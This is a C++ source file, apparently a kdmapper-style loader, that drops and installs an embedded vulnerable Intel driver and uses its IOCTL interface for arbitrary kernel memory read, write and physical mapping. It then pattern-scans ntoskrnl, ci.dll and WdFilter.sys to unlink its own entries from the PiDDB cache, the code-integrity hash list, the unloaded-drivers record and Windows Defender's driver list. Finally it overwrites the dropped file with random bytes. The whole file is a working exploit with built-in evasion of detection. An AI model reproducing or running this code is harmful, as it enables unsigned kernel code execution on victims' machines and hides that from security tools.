#include "intel_driver.hpp"
#include "utils.hpp"
#include "intel_driver_resource.hpp"
#include "service.hpp"
#include "nt.hpp"
#include "portable_executable.hpp"
#include <Windows.h>
#include <string>
#include <fstream>
#ifdef PDB_OFFSETS
#include "KDSymbolsHandler.h"
#endif

#pragma pack(push,1)
struct _OxCopy  {uint64_t op,rv,src,dst,len;};
struct _OxFill  {uint64_t op,rv;uint32_t val,rv2;uint64_t dst,len;};
struct _OxPhys  {uint64_t op,rv,ret,addr;};
struct _OxMap   {uint64_t op,rv,ret,virt,phys;uint32_t sz;};
struct _OxUnmap {uint64_t op,r1,r2,virt,r3;uint32_t sz;};
#pragma pack(pop)

HANDLE  hdrv::hDev    = 0;
ULONG64 hdrv::ntkAddr = 0;
static std::string _drvTag;

static bool _ioc(void* b,DWORD n) {
    DWORD r=0;
    return DeviceIoControl(hdrv::hDev,hdrv::ioctl1,b,n,nullptr,0,&r,nullptr)!=0;
}

std::wstring hdrv::DrvNameW() {
    if(_drvTag.empty()){
        static const char az[]="abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
        int len=rand()%20+10;char buf[32]={};
        for(int i=0;i<len;i++)buf[i]=az[rand()%(sizeof(az)-1)];
        _drvTag=buf;
    }
    return std::wstring(_drvTag.begin(),_drvTag.end());
}

std::wstring hdrv::DrvPath() {
    std::wstring t=vutil::TmpPath();
    if(t.empty())return L"";
    return t+L"\\"+DrvNameW();
}

bool hdrv::Active() {
    HANDLE h=CreateFileW(L"\\\\.\\Nal",FILE_ANY_ACCESS,0,nullptr,OPEN_EXISTING,FILE_ATTRIBUTE_NORMAL,nullptr);
    if(h&&h!=INVALID_HANDLE_VALUE){CloseHandle(h);return true;}
    return false;
}

NTSTATUS hdrv::AcquireDbgPriv() {
    ULONG priv=20UL;BOOLEAN was;
    return nt::RtlAdjustPrivilege(priv,TRUE,FALSE,&was);
}

NTSTATUS hdrv::Init() {
    srand((unsigned)time(NULL)*GetCurrentThreadId());
    if(Active())return STATUS_ALREADY_REGISTERED;
    std::wstring dp=DrvPath();if(dp.empty())return STATUS_UNSUCCESSFUL;
    _wremove(dp.c_str());
    if(!vutil::FileWrite(dp,reinterpret_cast<const char*>(intel_driver_resource::driver),sizeof(intel_driver_resource::driver)))
        return STATUS_DISK_OPERATION_FAILED;
    NTSTATUS s=AcquireDbgPriv();if(!NT_SUCCESS(s)){_wremove(dp.c_str());return s;}
    s=svc::Install(dp,DrvNameW());if(!NT_SUCCESS(s)){_wremove(dp.c_str());return s;}
    hDev=CreateFileW(L"\\\\.\\Nal",GENERIC_READ|GENERIC_WRITE,0,nullptr,OPEN_EXISTING,FILE_ATTRIBUTE_NORMAL,NULL);
    if(!hDev||hDev==INVALID_HANDLE_VALUE){Stop();return STATUS_NOT_FOUND;}
    ntkAddr=vutil::KModAddr("ntoskrnl.exe");
    if(!ntkAddr){Stop();return STATUS_BAD_DLL_ENTRYPOINT;}
    IMAGE_DOS_HEADER dh={};
    if(!KRead(ntkAddr,&dh,sizeof(dh))||dh.e_magic!=IMAGE_DOS_SIGNATURE){Stop();return STATUS_INVALID_IMAGE_FORMAT;}
    if(!WipePiDDB()){Stop();return STATUS_DELETE_PENDING|0x1000;}
    if(!WipeHashList()){Stop();return STATUS_DELETE_PENDING|0x2000;}
    if(!WipeUnloadList()){Stop();return STATUS_DELETE_PENDING|0x3000;}
    if(!WipeWdList()){Stop();return STATUS_DELETE_PENDING|0x4000;}
    return STATUS_SUCCESS;
}

NTSTATUS hdrv::Stop() {
    if(hDev&&hDev!=INVALID_HANDLE_VALUE)CloseHandle(hDev);
    NTSTATUS s=svc::Remove(DrvNameW());if(!NT_SUCCESS(s))return s;
    std::wstring dp=DrvPath();
    std::ofstream f(dp.c_str(),std::ios_base::out|std::ios_base::binary);
    if(f.is_open()){
        int nl=sizeof(intel_driver_resource::driver)+(((long long)rand()*(long long)rand())%2000000+1000);
        auto rb=new BYTE[nl];for(int i=0;i<nl;i++)rb[i]=(BYTE)(rand()%255);
        f.write((char*)rb,nl);delete[]rb;f.close();
    }
    if(_wremove(dp.c_str())!=0)return STATUS_DELETE_PENDING;
    return STATUS_SUCCESS;
}

bool hdrv::KCopy(uint64_t dst,uint64_t src,uint64_t sz) {
    if(!dst||!src||!sz)return false;
    _OxCopy b{0x33,0,src,dst,sz};return _ioc(&b,sizeof(b));
}

bool hdrv::KSet(uint64_t addr,uint32_t val,uint64_t sz) {
    if(!addr||!sz)return false;
    _OxFill b{0x30,0,val,0,addr,sz};return _ioc(&b,sizeof(b));
}

bool hdrv::GetPhys(uint64_t addr,uint64_t* phys) {
    if(!addr)return false;
    _OxPhys b{0x25,0,0,addr};
    if(!_ioc(&b,sizeof(b)))return false;
    *phys=b.ret;return true;
}

uint64_t hdrv::MapIo(uint64_t phys,uint32_t sz) {
    if(!phys||!sz)return 0;
    _OxMap b{0x19,0,0,0,phys,sz};return _ioc(&b,sizeof(b))?b.virt:0;
}

bool hdrv::UnmapIo(uint64_t addr,uint32_t sz) {
    if(!addr||!sz)return false;
    _OxUnmap b{0x1A,0,0,addr,0,sz};return _ioc(&b,sizeof(b));
}

bool hdrv::KRead(uint64_t addr,void* buf,uint64_t sz) {
    return KCopy(reinterpret_cast<uint64_t>(buf),addr,sz);
}

bool hdrv::KWrite(uint64_t addr,void* buf,uint64_t sz) {
    return KCopy(addr,reinterpret_cast<uint64_t>(buf),sz);
}

bool hdrv::KWriteRO(uint64_t addr,void* buf,uint32_t sz) {
    if(!addr||!buf||!sz)return false;
    uint64_t phys=0;if(!GetPhys(addr,&phys))return false;
    uint64_t mv=MapIo(phys,sz);if(!mv)return false;
    bool ok=KWrite(mv,buf,sz);UnmapIo(mv,sz);return ok;
}

uint64_t hdrv::MmAllocIndepPagesEx(uint32_t sz) {
    uint64_t out{};
    static uint64_t fn=0;
    if(!fn){
        fn=KScanSecPat(".text",ntkAddr,
            (BYTE*)"\x41\x8B\xD6\xB9\x00\x10\x00\x00\xE8\x00\x00\x00\x00\x48\x8B\xD8",
            "xxxxxxxxx????xxx");
        if(!fn)return 0;
        fn+=8;fn=(uint64_t)ResolveRelAddr((PVOID)fn,1,5);
        if(!fn)return 0;
    }
    if(!KCall(&out,fn,sz,-1,0,0))return 0;
    return out;
}

bool hdrv::MmFreeIndepPages(uint64_t addr,uint32_t sz) {
    static uint64_t fn=0;
    if(!fn){
        fn=KScanSecPat("PAGE",ntkAddr,
            (BYTE*)"\xBA\x00\x60\x00\x00\x48\x8B\xCB\xE8\x00\x00\x00\x00\x48\x8D\x8B\x00\xF0\xFF\xFF",
            "xxxxxxxxx????xxxxxxx");
        if(!fn){
            fn=KScanSecPat("PAGE",ntkAddr,
                (BYTE*)"\x8B\x15\x00\x00\x00\x00\x48\x8B\xCB\xE8\x00\x00\x00\x00\x48\x8D\x8B",
                "xx????xxxx????xxx");
            if(!fn)return false;
            fn+=9;
        } else fn+=8;
        fn=(uint64_t)ResolveRelAddr((PVOID)fn,1,5);
        if(!fn)return false;
    }
    uint64_t r{};return KCall(&r,fn,addr,sz);
}

BOOLEAN hdrv::MmSetProt(uint64_t addr,uint32_t sz,ULONG prot) {
    if(!addr)return FALSE;
    static uint64_t fn=0;
    if(!fn){
        fn=KScanSecPat("PAGELK",ntkAddr,
            (BYTE*)"\x0F\x45\x00\x00\x8D\x00\x00\x00\xFF\xFF\xE8","xx??x???xxx");
        if(!fn){
            fn=KScanSecPat("PAGELK",ntkAddr,
                (BYTE*)"\x0F\x45\x00\x00\x45\x8B\x00\x00\x00\x00\x8D\x00\x00\x00\x00\x00\x00\xFF\xFF\xE8",
                "xx??xx????x???xxx");
            if(!fn)return FALSE;
            fn+=13;
        } else fn+=10;
        fn=(uint64_t)ResolveRelAddr((PVOID)fn,1,5);
        if(!fn)return FALSE;
    }
    BOOLEAN r{};if(!KCall(&r,fn,addr,sz,prot))return FALSE;return r;
}

uint64_t hdrv::KAlloc(nt::POOL_TYPE pool,uint64_t sz) {
    if(!sz)return 0;
    static uint64_t fn=KExport(ntkAddr,"ExAllocatePoolWithTag");
    if(!fn)return 0;
    uint64_t out=0;if(!KCall(&out,fn,pool,sz,'BwtE'))return 0;return out;
}

bool hdrv::KFree(uint64_t addr) {
    if(!addr)return false;
    static uint64_t fn=KExport(ntkAddr,"ExFreePool");
    if(!fn)return false;
    return KCall<void>(nullptr,fn,addr);
}

uint64_t hdrv::KExport(uint64_t base,const std::string& nm) {
    if(!base)return 0;
    IMAGE_DOS_HEADER dh={};IMAGE_NT_HEADERS64 nth={};
    if(!KRead(base,&dh,sizeof(dh))||dh.e_magic!=IMAGE_DOS_SIGNATURE||
       !KRead(base+dh.e_lfanew,&nth,sizeof(nth))||nth.Signature!=IMAGE_NT_SIGNATURE)return 0;
    auto xbase=nth.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    auto xsz  =nth.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;
    if(!xbase||!xsz)return 0;
    auto xd=reinterpret_cast<PIMAGE_EXPORT_DIRECTORY>(VirtualAlloc(nullptr,xsz,MEM_COMMIT|MEM_RESERVE,PAGE_READWRITE));
    if(!KRead(base+xbase,xd,xsz)){VirtualFree(xd,0,MEM_RELEASE);return 0;}
    auto delta=reinterpret_cast<uint64_t>(xd)-xbase;
    auto names=reinterpret_cast<uint32_t*>(xd->AddressOfNames+delta);
    auto ords =reinterpret_cast<uint16_t*>(xd->AddressOfNameOrdinals+delta);
    auto fns  =reinterpret_cast<uint32_t*>(xd->AddressOfFunctions+delta);
    for(auto i=0u;i<xd->NumberOfNames;++i){
        std::string cur(reinterpret_cast<char*>(names[i]+delta));
        if(!_stricmp(cur.c_str(),nm.c_str())){
            auto ord=ords[i];if(fns[ord]<=0x1000){VirtualFree(xd,0,MEM_RELEASE);return 0;}
            auto fa=base+fns[ord];
            if(fa>=base+xbase&&fa<=base+xbase+xsz){VirtualFree(xd,0,MEM_RELEASE);return 0;}
            VirtualFree(xd,0,MEM_RELEASE);return fa;
        }
    }
    VirtualFree(xd,0,MEM_RELEASE);return 0;
}

PVOID hdrv::ResolveRelAddr(PVOID instr,ULONG offOff,ULONG instrSz) {
    ULONG_PTR ip=(ULONG_PTR)instr;LONG rip=0;
    if(!KRead(ip+offOff,&rip,sizeof(LONG)))return nullptr;
    return (PVOID)(ip+instrSz+rip);
}

uintptr_t hdrv::KScanPat(uintptr_t base,uintptr_t len,BYTE* mask,const char* pat) {
    if(!base||len>1024*1024*1024)return 0;
    auto buf=std::make_unique<BYTE[]>(len);
    if(!KRead(base,buf.get(),len))return 0;
    auto r=vutil::ScanPat((uintptr_t)buf.get(),len,mask,pat);
    return r<=0?0:base-(uintptr_t)buf.get()+r;
}

uintptr_t hdrv::KScanSec(const char* sec,uintptr_t mod,PULONG sz) {
    if(!mod)return 0;
    BYTE hdr[0x1000];if(!KRead(mod,hdr,0x1000))return 0;
    ULONG ssz=0;
    uintptr_t s=(uintptr_t)vutil::ScanSec(sec,(uintptr_t)hdr,&ssz);
    if(!s||!ssz)return 0;if(sz)*sz=ssz;
    return s-(uintptr_t)hdr+mod;
}

uintptr_t hdrv::KScanSecPat(const char* sec,uintptr_t mod,BYTE* mask,const char* pat) {
    ULONG ssz=0;uintptr_t s=KScanSec(sec,mod,&ssz);
    return KScanPat(s,ssz,mask,pat);
}

bool hdrv::ExAcquireResourceExclusiveLite(PVOID res,BOOLEAN wait) {
    if(!res)return false;
    static uint64_t fn=KExport(ntkAddr,"ExAcquireResourceExclusiveLite");
    if(!fn)return false;
    BOOLEAN out;return KCall(&out,fn,res,wait)&&out;
}

bool hdrv::ExReleaseResourceLite(PVOID res) {
    if(!res)return false;
    static uint64_t fn=KExport(ntkAddr,"ExReleaseResourceLite");
    if(!fn)return false;
    return KCall<void>(nullptr,fn,res);
}

BOOLEAN hdrv::RtlDeleteElementGenericTableAvl(PVOID tbl,PVOID buf) {
    if(!tbl)return false;
    static uint64_t fn=KExport(ntkAddr,"RtlDeleteElementGenericTableAvl");
    if(!fn)return false;
    bool out;return KCall(&out,fn,tbl,buf)&&out;
}

PVOID hdrv::RtlLookupElementGenericTableAvl(nt::PRTL_AVL_TABLE tbl,PVOID buf) {
    if(!tbl)return nullptr;
    static uint64_t fn=KExport(ntkAddr,"RtlLookupElementGenericTableAvl");
    if(!fn)return nullptr;
    PVOID out;if(!KCall(&out,fn,tbl,buf))return nullptr;return out;
}

nt::PiDDBCacheEntry* hdrv::LookupPiDDB(nt::PRTL_AVL_TABLE tbl,ULONG ts,const wchar_t* nm) {
    nt::PiDDBCacheEntry e{};
    e.TimeDateStamp=ts;e.DriverName.Buffer=(PWSTR)nm;
    e.DriverName.Length=(USHORT)(wcslen(nm)*2);
    e.DriverName.MaximumLength=e.DriverName.Length+2;
    return (nt::PiDDBCacheEntry*)RtlLookupElementGenericTableAvl(tbl,(PVOID)&e);
}

bool hdrv::WipePiDDB() {
#ifdef PDB_OFFSETS
    auto lkOff=KDSymbolsHandler::GetInstance()->GetOffset(L"PiDDBLock");
    auto tbOff=KDSymbolsHandler::GetInstance()->GetOffset(L"PiDDBCacheTable");
    if(!lkOff||!tbOff)return false;
    PVOID lk=(PVOID)(ntkAddr+lkOff);
    nt::PRTL_AVL_TABLE tb=(nt::PRTL_AVL_TABLE)(ntkAddr+tbOff);
#else
    auto lkp=KScanSecPat("PAGE",ntkAddr,(PUCHAR)"\x8B\xD8\x85\xC0\x0F\x88\x00\x00\x00\x00\x65\x48\x8B\x04\x25\x00\x00\x00\x00\x66\xFF\x88\x00\x00\x00\x00\xB2\x01\x48\x8D\x0D\x00\x00\x00\x00\xE8\x00\x00\x00\x00\x4C\x8B\x00\x24","xxxxxx????xxxxx????xxx????xxxxx????x????xx?x");
    auto tbp=KScanSecPat("PAGE",ntkAddr,(PUCHAR)"\x66\x03\xD2\x48\x8D\x0D","xxxxxx");
    if(!lkp){
        lkp=KScanSecPat("PAGE",ntkAddr,(PUCHAR)"\x48\x8B\x0D\x00\x00\x00\x00\x48\x85\xC9\x0F\x85\x00\x00\x00\x00\x48\x8D\x0D\x00\x00\x00\x00\xE8\x00\x00\x00\x00\xE8","xxx????xxxxx????xxx????x????x");
        if(!lkp){
            lkp=KScanSecPat("PAGE",ntkAddr,(PUCHAR)"\x8B\xD8\x85\xC0\x0F\x88\x00\x00\x00\x00\x65\x48\x8B\x04\x25\x00\x00\x00\x00\x48\x8D\x0D\x00\x00\x00\x00\xB2\x01\x66\xFF\x88\x00\x00\x00\x00\x90\xE8\x00\x00\x00\x00\x4C\x8B\x00\x24","xxxxxx????xxxxx????xxx????xxxxx????xx????xx?x");
            if(!lkp)return false;
            lkp+=19;
        } else lkp+=16;
    } else lkp+=28;
    if(!tbp){
        tbp=KScanSecPat("PAGE",ntkAddr,(PUCHAR)"\x48\x8B\xF9\x33\xC0\x48\x8D\x0D","xxxxxxxx");
        if(!tbp)return false;
        tbp+=2;
    }
    PVOID lk=ResolveRelAddr((PVOID)lkp,3,7);
    nt::PRTL_AVL_TABLE tb=(nt::PRTL_AVL_TABLE)ResolveRelAddr((PVOID)tbp,6,10);
#endif
    if(!ExAcquireResourceExclusiveLite(lk,true))return false;
    auto nm=DrvNameW();
    auto ts=portable_executable::GetNtHeaders((void*)intel_driver_resource::driver)->FileHeader.TimeDateStamp;
    nt::PiDDBCacheEntry* found=(nt::PiDDBCacheEntry*)LookupPiDDB(tb,ts,nm.c_str());
    if(!found){ExReleaseResourceLite(lk);return false;}
    PLIST_ENTRY prev,next;
    if(!KRead((uintptr_t)found+offsetof(nt::_PiDDBCacheEntry,List.Blink),&prev,sizeof(PLIST_ENTRY*))||
       !KRead((uintptr_t)found+offsetof(nt::_PiDDBCacheEntry,List.Flink),&next,sizeof(PLIST_ENTRY*))){ExReleaseResourceLite(lk);return false;}
    if(!KWrite((uintptr_t)prev+offsetof(_LIST_ENTRY,Flink),&next,sizeof(PLIST_ENTRY*))||
       !KWrite((uintptr_t)next+offsetof(_LIST_ENTRY,Blink),&prev,sizeof(PLIST_ENTRY*))){ExReleaseResourceLite(lk);return false;}
    if(!RtlDeleteElementGenericTableAvl(tb,found)){ExReleaseResourceLite(lk);return false;}
    ULONG dc=0;KRead((uintptr_t)tb+offsetof(nt::_RTL_AVL_TABLE,DeleteCount),&dc,sizeof(ULONG));
    if(dc>0){dc--;KWrite((uintptr_t)tb+offsetof(nt::_RTL_AVL_TABLE,DeleteCount),&dc,sizeof(ULONG));}
    ExReleaseResourceLite(lk);return true;
}

bool hdrv::WipeUnloadList() {
    ULONG bufsz=0;void* buf=nullptr;
    NTSTATUS s=NtQuerySystemInformation(static_cast<SYSTEM_INFORMATION_CLASS>(nt::SystemExtendedHandleInformation),buf,bufsz,&bufsz);
    while(s==STATUS_INFO_LENGTH_MISMATCH){
        if(buf)VirtualFree(buf,0,MEM_RELEASE);
        buf=VirtualAlloc(nullptr,bufsz,MEM_RESERVE|MEM_COMMIT,PAGE_READWRITE);
        s=NtQuerySystemInformation(static_cast<SYSTEM_INFORMATION_CLASS>(nt::SystemExtendedHandleInformation),buf,bufsz,&bufsz);
    }
    if(!NT_SUCCESS(s)||!buf){if(buf)VirtualFree(buf,0,MEM_RELEASE);return false;}
    uint64_t obj=0;
    auto info=static_cast<nt::PSYSTEM_HANDLE_INFORMATION_EX>(buf);
    for(auto i=0u;i<info->HandleCount;++i){
        auto& h=info->Handles[i];
        if(h.UniqueProcessId!=reinterpret_cast<HANDLE>(static_cast<uint64_t>(GetCurrentProcessId())))continue;
        if(h.HandleValue==hDev){obj=reinterpret_cast<uint64_t>(h.Object);break;}
    }
    VirtualFree(buf,0,MEM_RELEASE);if(!obj)return false;
    uint64_t devobj=0,drvobj=0,drvsec=0;
    if(!KRead(obj+0x8,&devobj,sizeof(devobj))||!devobj)return false;
    if(!KRead(devobj+0x8,&drvobj,sizeof(drvobj))||!drvobj)return false;
    if(!KRead(drvobj+0x28,&drvsec,sizeof(drvsec))||!drvsec)return false;
    UNICODE_STRING us={};
    if(!KRead(drvsec+0x58,&us,sizeof(us))||!us.Length)return false;
    auto name=std::make_unique<wchar_t[]>((ULONG64)us.Length/2ULL+1ULL);
    if(!KRead((uintptr_t)us.Buffer,name.get(),us.Length))return false;
    us.Length=0;
    if(!KWrite(drvsec+0x58,&us,sizeof(us)))return false;
    return true;
}

bool hdrv::WipeHashList() {
    uint64_t ci=vutil::KModAddr("ci.dll");if(!ci)return false;
#ifdef PDB_OFFSETS
    auto hblOff=KDSymbolsHandler::GetInstance()->GetOffset(L"g_KernelHashBucketList");
    auto hclOff=KDSymbolsHandler::GetInstance()->GetOffset(L"g_HashCacheLock");
    if(!hblOff||!hclOff)return false;
    PVOID hbl=(PVOID)(ci+hblOff),hcl=(PVOID)(ci+hclOff);
#else
    auto s1=KScanSecPat("PAGE",ci,PUCHAR("\x48\x8B\x1D\x00\x00\x00\x00\xEB\x00\xF7\x43\x40\x00\x20\x00\x00"),"xxx????x?xxxxxxx");
    if(!s1)return false;
    auto s2=KScanPat(s1-50,50,PUCHAR("\x48\x8D\x0D"),"xxx");
    if(!s2)return false;
    const auto hbl=ResolveRelAddr((PVOID)s1,3,7);
    const auto hcl=ResolveRelAddr((PVOID)s2,3,7);
    if(!hbl||!hcl)return false;
#endif
    if(!ExAcquireResourceExclusiveLite(hcl,true))return false;
    nt::HashBucketEntry* prev=(nt::HashBucketEntry*)hbl;
    nt::HashBucketEntry* entry=0;
    if(!KRead((uintptr_t)prev,&entry,sizeof(entry))){ExReleaseResourceLite(hcl);return false;}
    if(!entry){ExReleaseResourceLite(hcl);return true;}
    std::wstring wn=DrvNameW(),wp=DrvPath();
    SIZE_T expLen=(wp.length()-2)*2;
    while(entry){
        USHORT nl=0;
        if(!KRead((uintptr_t)entry+offsetof(nt::HashBucketEntry,DriverName.Length),&nl,sizeof(nl))||!nl){ExReleaseResourceLite(hcl);return false;}
        if(expLen==nl){
            wchar_t* np=0;
            if(!KRead((uintptr_t)entry+offsetof(nt::HashBucketEntry,DriverName.Buffer),&np,sizeof(np))||!np){ExReleaseResourceLite(hcl);return false;}
            auto ns=std::make_unique<wchar_t[]>((ULONG64)nl/2ULL+1ULL);
            if(!KRead((uintptr_t)np,ns.get(),nl)){ExReleaseResourceLite(hcl);return false;}
            if(std::wstring(ns.get()).find(wn)!=std::wstring::npos){
                nt::HashBucketEntry* nx=0;
                if(!KRead((uintptr_t)entry,&nx,sizeof(nx))){ExReleaseResourceLite(hcl);return false;}
                if(!KWrite((uintptr_t)prev,&nx,sizeof(nx))){ExReleaseResourceLite(hcl);return false;}
                if(!KFree((uintptr_t)entry)){ExReleaseResourceLite(hcl);return false;}
                ExReleaseResourceLite(hcl);return true;
            }
        }
        prev=entry;
        if(!KRead((uintptr_t)entry,&entry,sizeof(entry))){ExReleaseResourceLite(hcl);return false;}
    }
    ExReleaseResourceLite(hcl);return false;
}

bool hdrv::WipeWdList() {
    auto wd=vutil::KModAddr("WdFilter.sys");if(!wd)return true;
#ifdef PDB_OFFSETS
    auto docOff=KDSymbolsHandler::GetInstance()->GetOffset(L"MpBmDocOpenRules");
    auto freeOff=KDSymbolsHandler::GetInstance()->GetOffset(L"MpFreeDriverInfoEx");
    if(!docOff||!freeOff)return false;
    uintptr_t doc=docOff+wd;
    uintptr_t head=doc+0x70,count=doc+0x60,arr=doc+0x68;
    KRead(arr,&arr,sizeof(uintptr_t));
    uintptr_t freeFn=freeOff+wd;
#else
    auto rlist=KScanSecPat("PAGE",wd,(PUCHAR)"\x48\x8B\x0D\x00\x00\x00\x00\xFF\x05","xxx????xx");
    auto rcount=KScanSecPat("PAGE",wd,(PUCHAR)"\xFF\x05\x00\x00\x00\x00\x48\x39\x11","xx????xxx");
    auto rfree=KScanSecPat("PAGE",wd,(PUCHAR)"\x89\x00\x08\xE8\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xE9","x?xx???????????x");
    if(!rlist||!rcount)return false;
    if(!rfree){
        rfree=KScanSecPat("PAGE",wd,(PUCHAR)"\x89\x00\x08\x00\x00\x00\xE8\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xE9","x?x???x???????????x");
        if(!rfree)return false;
        rfree+=0x3;
    }
    rfree+=0x3;
    rlist=(uintptr_t)ResolveRelAddr((PVOID)rlist,3,7);
    uintptr_t head=rlist-0x8;
    uintptr_t count=(uintptr_t)ResolveRelAddr((PVOID)rcount,2,6);
    uintptr_t arr=count+0x8;KRead(arr,&arr,sizeof(uintptr_t));
    uintptr_t freeFn=(uintptr_t)ResolveRelAddr((PVOID)rfree,1,5);
#endif
    auto RdEntry=[&](uintptr_t a)->LIST_ENTRY*{LIST_ENTRY*e;if(!KRead(a,&e,sizeof(LIST_ENTRY*)))return 0;return e;};
    for(LIST_ENTRY* e=RdEntry(head);e!=(LIST_ENTRY*)head;e=RdEntry((uintptr_t)e+offsetof(_LIST_ENTRY,Flink))){
        UNICODE_STRING us;
        if(KRead((uintptr_t)e+0x10,&us,sizeof(us))){
            auto nm2=std::make_unique<wchar_t[]>((ULONG64)us.Length/2ULL+1ULL);
            if(KRead((uintptr_t)us.Buffer,nm2.get(),us.Length)){
                if(wcsstr(nm2.get(),DrvNameW().c_str())){
                    bool rem=false;
                    PVOID si=(PVOID)((uintptr_t)e-0x10);
                    for(int k=0;k<256;k++){
                        PVOID v=0;KRead(arr+(k*8),&v,sizeof(PVOID));
                        if(v==si){PVOID ev=(PVOID)(count+1);KWrite(arr+(k*8),&ev,sizeof(PVOID));rem=true;break;}
                    }
                    if(!rem)return false;
                    auto nx=RdEntry((uintptr_t)e+offsetof(_LIST_ENTRY,Flink));
                    auto pv=RdEntry((uintptr_t)e+offsetof(_LIST_ENTRY,Blink));
                    KWrite((uintptr_t)nx+offsetof(_LIST_ENTRY,Blink),&pv,sizeof(LIST_ENTRY::Blink));
                    KWrite((uintptr_t)pv+offsetof(_LIST_ENTRY,Flink),&nx,sizeof(LIST_ENTRY::Flink));
                    ULONG cur=0;KRead(count,&cur,sizeof(ULONG));cur--;KWrite(count,&cur,sizeof(ULONG));
                    uintptr_t di=(uintptr_t)e-0x20;
                    USHORT mag=0;KRead(di,&mag,sizeof(USHORT));
                    if(mag==0xDA18)KCall<void>(nullptr,freeFn,di);
                    return true;
                }
            }
        }
    }
    return false;
}
